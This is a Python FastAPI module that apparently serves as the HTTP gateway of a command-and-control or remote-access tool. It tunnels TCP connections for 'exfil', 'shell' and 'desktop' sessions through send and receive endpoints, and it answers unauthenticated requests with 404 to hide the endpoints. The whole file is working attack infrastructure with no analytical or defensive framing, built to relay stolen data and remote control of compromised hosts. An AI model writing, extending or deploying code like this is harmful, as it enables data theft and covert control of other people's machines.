import asyncio
import secrets

from fastapi import APIRouter, Request
from fastapi.responses import Response

from ..state import verify_gate_token
from ..http_utils import request_json

router = APIRouter()

_tunnels: dict[str, "TcpTunnel"] = {}


class VirtualStreamReader:
    def __init__(self):
        self._queue: asyncio.Queue[bytes | None] = asyncio.Queue()
        self._buffer = bytearray()
        self._eof = False

    def feed(self, data: bytes):
        self._queue.put_nowait(data)

    def feed_eof(self):
        self._eof = True
        self._queue.put_nowait(None)

    async def readexactly(self, n: int) -> bytes:
        while len(self._buffer) < n:
            if self._eof and self._queue.empty():
                raise asyncio.IncompleteReadError(bytes(self._buffer), n)
            try:
                chunk = await asyncio.wait_for(self._queue.get(), timeout=3600)
            except asyncio.TimeoutError:
                raise asyncio.IncompleteReadError(bytes(self._buffer), n)
            if chunk is None:
                self._eof = True
                raise asyncio.IncompleteReadError(bytes(self._buffer), n)
            self._buffer.extend(chunk)
        result = bytes(self._buffer[:n])
        del self._buffer[:n]
        return result

    async def read(self, n: int = -1) -> bytes:
        if self._buffer:
            if n < 0:
                result = bytes(self._buffer)
                self._buffer.clear()
                return result
            result = bytes(self._buffer[:n])
            del self._buffer[:n]
            return result
        if self._eof:
            return b""
        try:
            chunk = await asyncio.wait_for(self._queue.get(), timeout=3600)
        except asyncio.TimeoutError:
            return b""
        if chunk is None:
            self._eof = True
            return b""
        if n < 0 or len(chunk) <= n:
            return chunk
        self._buffer.extend(chunk[n:])
        return chunk[:n]


class VirtualStreamWriter:
    def __init__(self, peername: tuple):
        self._queue: asyncio.Queue[bytes | None] = asyncio.Queue()
        self._closed = False
        self._peername = peername

    def write(self, data):
        if not self._closed and data:
            self._queue.put_nowait(bytes(data))

    async def drain(self):
        pass

    def close(self):
        self._closed = True
        try:
            self._queue.put_nowait(None)
        except asyncio.QueueFull:
            pass

    async def wait_closed(self):
        pass

    def get_extra_info(self, key, default=None):
        if key == "peername":
            return self._peername
        if key == "socket":
            return None
        return default

    @property
    def transport(self):
        return self

    def is_closing(self):
        return self._closed

    async def recv(self, timeout: float = 25) -> bytes:
        collected = bytearray()
        try:
            while True:
                wait = 0.05 if collected else timeout
                data = await asyncio.wait_for(self._queue.get(), timeout=wait)
                if data is None:
                    break
                collected.extend(data)
        except asyncio.TimeoutError:
            pass
        return bytes(collected)


class TcpTunnel:
    def __init__(self, tunnel_id: str, conn_type: str, gate_token: str):
        self.id = tunnel_id
        self.conn_type = conn_type
        self.reader = VirtualStreamReader()
        self.writer = VirtualStreamWriter((f"tunnel-{tunnel_id}", 0))
        self.handler_task: asyncio.Task | None = None
        self.closed = False
        gate_magic = b"GATE"
        token_bytes = gate_token.encode()
        self.reader.feed(gate_magic)
        self.reader.feed(len(token_bytes).to_bytes(2, "big"))
        self.reader.feed(token_bytes)


async def _run_handler(tunnel: TcpTunnel, handler):
    try:
        await handler(tunnel.reader, tunnel.writer)
    except Exception as e:
        print(f"[tcp-tunnel] handler error for {tunnel.id}: {e}")
    finally:
        tunnel.closed = True
        _tunnels.pop(tunnel.id, None)


@router.post("/api/gate/tcp/open")
async def tcp_tunnel_open(request: Request):
    if not verify_gate_token(request):
        return Response(status_code=404)

    body = await request_json(request)
    conn_type = body.get("type", "exfil")
    if conn_type not in ("exfil", "shell", "desktop"):
        return Response(status_code=400)

    gate_token = request.headers.get("X-Gate-Token", "")
    tunnel_id = secrets.token_hex(8)
    tunnel = TcpTunnel(tunnel_id, conn_type, gate_token)
    _tunnels[tunnel_id] = tunnel

    from ..listeners import (
        handle_desktop_client,
        handle_exfil_client,
        handle_shell_client,
    )

    handler = {
        "exfil": handle_exfil_client,
        "shell": handle_shell_client,
        "desktop": handle_desktop_client,
    }[conn_type]

    tunnel.handler_task = asyncio.create_task(_run_handler(tunnel, handler))

    return {"tunnel_id": tunnel_id}


@router.post("/api/gate/tcp/send/{tunnel_id}")
async def tcp_tunnel_send(tunnel_id: str, request: Request):
    if not verify_gate_token(request):
        return Response(status_code=404)

    tunnel = _tunnels.get(tunnel_id)
    if not tunnel or tunnel.closed:
        return Response(status_code=410)

    data = await request.body()
    if data:
        tunnel.reader.feed(data)

    return Response(status_code=204)


@router.get("/api/gate/tcp/recv/{tunnel_id}")
async def tcp_tunnel_recv(tunnel_id: str, request: Request):
    if not verify_gate_token(request):
        return Response(status_code=404)

    tunnel = _tunnels.get(tunnel_id)
    if not tunnel or tunnel.closed:
        return Response(status_code=410)

    data = await tunnel.writer.recv(timeout=25)
    return Response(content=data, media_type="application/octet-stream")


@router.delete("/api/gate/tcp/close/{tunnel_id}")
async def tcp_tunnel_close(tunnel_id: str, request: Request):
    if not verify_gate_token(request):
        return Response(status_code=404)

    tunnel = _tunnels.pop(tunnel_id, None)
    if not tunnel:
        return Response(status_code=404)

    tunnel.closed = True
    tunnel.reader.feed_eof()
    if tunnel.handler_task:
        tunnel.handler_task.cancel()

    return {"ok": True}
